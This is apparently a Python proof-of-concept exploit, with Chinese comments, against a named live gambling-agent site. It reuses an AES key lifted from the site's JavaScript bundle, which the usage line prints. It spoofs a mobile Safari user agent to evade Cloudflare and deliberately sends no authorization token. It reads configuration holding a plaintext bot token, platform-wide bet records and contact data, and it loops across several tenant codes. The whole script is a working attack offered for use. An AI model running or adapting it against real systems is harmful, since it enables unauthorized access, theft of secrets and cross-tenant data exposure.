#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
独立代理管理端子域 /selfApi 未授权读取 PoC（白标博彩同族网关）
实测样本：https://m.sportv8agent.com/selfApi（Nuxt 3，baseUrl=__NUXT__.config.public.baseUrl）
关键点：
  1) AES-256-GCM 密钥硬编码在 /_nuxt/*.js，且与主站同族共用（实测 key 主站/代理端通用）
  2) 不带 authorization_jwt 即放行；带了非空值反而 402
  3) Cloudflare 对非浏览器 UA 的 POST 返回 403 error 1010 -> 必须用移动端 Safari UA

用法：
  python3 nuxt_selfapi_unauth_poc.py --base https://m.sportv8agent.com/selfApi \
      --key key396kjjfkdsflahdf9829uihha62hu --bc 90001001
  # 跨租户：--bc 30001001,50001001,90001001,90001003
"""
import argparse, base64, json, os, sys, time
import requests
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

MOBILE_SAFARI_UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) "
                    "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 "
                    "Mobile/15E148 Safari/604.1")


def enc(key: bytes, obj) -> str:
    iv = os.urandom(12)
    ct = AESGCM(key).encrypt(iv, json.dumps(obj, separators=(",", ":")).encode(), None)
    return base64.urlsafe_b64encode(iv + ct).decode().rstrip("=")


def dec(key: bytes, s: str):
    raw = base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
    return json.loads(AESGCM(key).decrypt(raw[:12], raw[12:], None))


def build_headers(bc: str, host: str) -> dict:
    # 逐个照抄前端 bundle 默认值；缺一个就 Request forbid
    return {
        "Content-Type": "application/json",
        "User-Agent": MOBILE_SAFARI_UA,     # 必须：否则 Cloudflare 1010
        "Accept": "application/json, text/plain, */*",
        "version": "1.0.0",
        "source": "h5",
        "business": "1",
        "timezone": "Asia/Shanghai",
        "business_code": bc,                # 租户开关
        "language": "zh-CN",
        "content_language": "zh-CN",
        "device_id": format(int(time.time() * 1000) % (16 ** 32), "032x"),
        "Origin": f"https://{host}",
        "Referer": f"https://{host}/",
        # 千万不要添加 authorization_jwt
    }


def call(sess, base, key, bc, path, env=None, timeout=20):
    host = base.split("//", 1)[1].split("/", 1)[0]
    url = base.rstrip("/") + path
    body = {"aes_data": enc(key, env or {})}
    r = sess.post(url, data=json.dumps(body), headers=build_headers(bc, host), timeout=timeout)
    text = r.text
    # Cloudflare 1010 判定（统一 UA 拦截层，不是应用拒绝）
    if r.status_code == 403 and ("1010" in text or len(text) < 900 and "cloudflare" in text.lower()):
        return {"_cf1010": True, "_len": len(text)}
    if r.status_code == 403 and len(text) < 900:
        return {"_cf1010": True, "_len": len(text), "_body": text[:300]}
    try:
        j = r.json()
    except Exception:
        return {"_raw": text[:300], "_http": r.status_code}
    out = {"_http": r.status_code, "code": j.get("code"), "message": j.get("message")}
    aes = (j.get("data") or {}).get("aes_data") if isinstance(j.get("data"), dict) else None
    if aes:
        try:
            out["data"] = dec(key, aes)
        except Exception as e:
            out["decrypt_error"] = repr(e)
    else:
        out["data"] = j.get("data")
    return out


READ_ENDPOINTS = [
    # (path, env, 说明)
    ("/common-api/common/getSiteSetting", {}, "站点配置：app_link/customer.domain/tg_login_boot(明文 bot token)"),
    ("/game-api-mic/api/v1/gameOrder/getPlatformGameOrderList", {"page": 1, "pageSize": 10}, "全平台实时投注流水"),
    ("/game-api-mic/api/v1/gameCategory/getGameCategoryList", {}, "游戏分类目录"),
    ("/active-api/v1/active/list", {}, "该租户活动配置"),
    ("/vip-api/v1/vip/getVipLevelSetting", {}, "VIP 等级与返水表"),
    ("/common-api/common/getCustomerList", {}, "客服/外部联系方式"),
]

# 阴性对照：这些路由确实挂鉴权，应当 code:401「未登录」
NEGATIVE_ENDPOINTS = [
    ("/agent-api/v1/teamManager/user/teamUserManagerList", {}),
    ("/agent-api/v1/teamManager/teamManagertOverview", {}),
    ("/nothis-zzz", {}),
]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="例 https://m.sportv8agent.com/selfApi")
    ap.add_argument("--key", required=True, help="32 字节 AES-256-GCM key，来自该站 bundle")
    ap.add_argument("--bc", default="90001001", help="business_code，逗号分隔可跨租户")
    ap.add_argument("--probe-negative", action="store_true", help="跑阴性对照")
    a = ap.parse_args()

    key = a.key.encode()
    assert len(key) == 32, "key 必须 32 字节"
    sess = requests.Session()

    for bc in [x.strip() for x in a.bc.split(",") if x.strip()]:
        print(f"\n===== business_code = {bc} =====")
        for path, env, note in READ_ENDPOINTS:
            res = call(sess, a.base, key, bc, path, env)
            if res.get("_cf1010"):
                print(f"[CF1010] {path}  -> 换移动端 Safari UA 后重试（当前 UA 被 CF UA 层拦）len={res.get('_len')}")
                continue
            ok = res.get("code") == 200 and res.get("data") is not None
            print(f"[{'OK ' if ok else 'ERR'}] {path}  code={res.get('code')} msg={res.get('message')}  # {note}")
            if ok:
                d = res["data"]
                preview = json.dumps(d, ensure_ascii=False)[:400]
                print("        " + preview)

    if a.probe_negative:
        print("\n===== 阴性对照（应 code:401 / 404，证明未转为后台身份） =====")
        for path, env in NEGATIVE_ENDPOINTS:
            res = call(sess, a.base, key, a.bc.split(",")[0].strip(), path, env)
            print(f"  {path} -> http={res.get('_http')} code={res.get('code')} msg={res.get('message')} raw={res.get('_raw','')}")


if __name__ == "__main__":
    main()